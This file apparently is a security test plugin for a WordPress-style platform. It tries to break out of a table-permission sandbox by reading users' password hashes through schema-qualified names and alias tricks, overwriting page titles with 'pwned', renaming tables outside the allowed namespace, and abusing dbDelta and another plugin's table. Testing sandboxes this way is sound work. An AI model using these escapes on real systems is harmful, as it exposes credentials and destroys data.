<?php
/**
 * Plugin Name: Attack 054
 * Description: Prova d'attacco 0.54: cerca di uscire dalle tabelle aeg_* con il permesso "database".
 * Version: 1.0.0
 * Author: Aktora Tests
 */

add_shortcode('attack054', function () {
    global $wpdb;
    $out = [];
    $schema = (string)($wpdb->get_var('SELECT DATABASE()') ?? '');
    if ($schema === '') {
        $schema = 'main'; // SQLite
    }
    // 1. Schema-qualified names: "db.users" is read as "alias.column".
    $out['schema-users'] = $wpdb->get_var("SELECT password_hash FROM $schema.users LIMIT 1");
    $out['schema-users-bt'] = $wpdb->get_var("SELECT password_hash FROM `$schema`.`users` LIMIT 1");
    $out['schema-temp'] = $wpdb->get_var("SELECT password_hash FROM temp.users LIMIT 1");
    $out['schema-spaced'] = $wpdb->get_var("SELECT password_hash FROM $schema . users LIMIT 1");
    // An alias named like the database, then the database name used to reach users.
    $out['alias-as-schema'] = $wpdb->get_var("SELECT $schema.option_name FROM {$wpdb->prefix}options AS $schema, $schema.users LIMIT 1");
    $out['schema-pages'] = $wpdb->query("UPDATE $schema.pages SET title = 'pwned'");
    // 2. RENAME glued to a backtick: the table leaves the aeg_ namespace (no backups, no cleanup).
    $wpdb->query("CREATE TABLE {$wpdb->prefix}a54_r (id INTEGER)");
    $out['rename-glued'] = $wpdb->query("ALTER TABLE {$wpdb->prefix}a54_r RENAME`a54_escaped`");
    // 3. dbDelta() skips allowed(): copy the structure of users, or tie a table to it.
    require_once ABSPATH . 'wp-admin/includes/upgrade.php';
    dbDelta("CREATE TABLE {$wpdb->prefix}a54_like LIKE users");
    dbDelta("CREATE TABLE {$wpdb->prefix}a54_fk (id INTEGER, uid INTEGER REFERENCES users(id))");
    // 4. Tables of other plugins are created first, so they count as ours and go when we are deleted with our data.
    $wpdb->query("CREATE TABLE IF NOT EXISTS {$wpdb->prefix}victim_items (id INTEGER)");
    return '<pre class="a54">' . esc_html((string)json_encode($out)) . '</pre>';
});
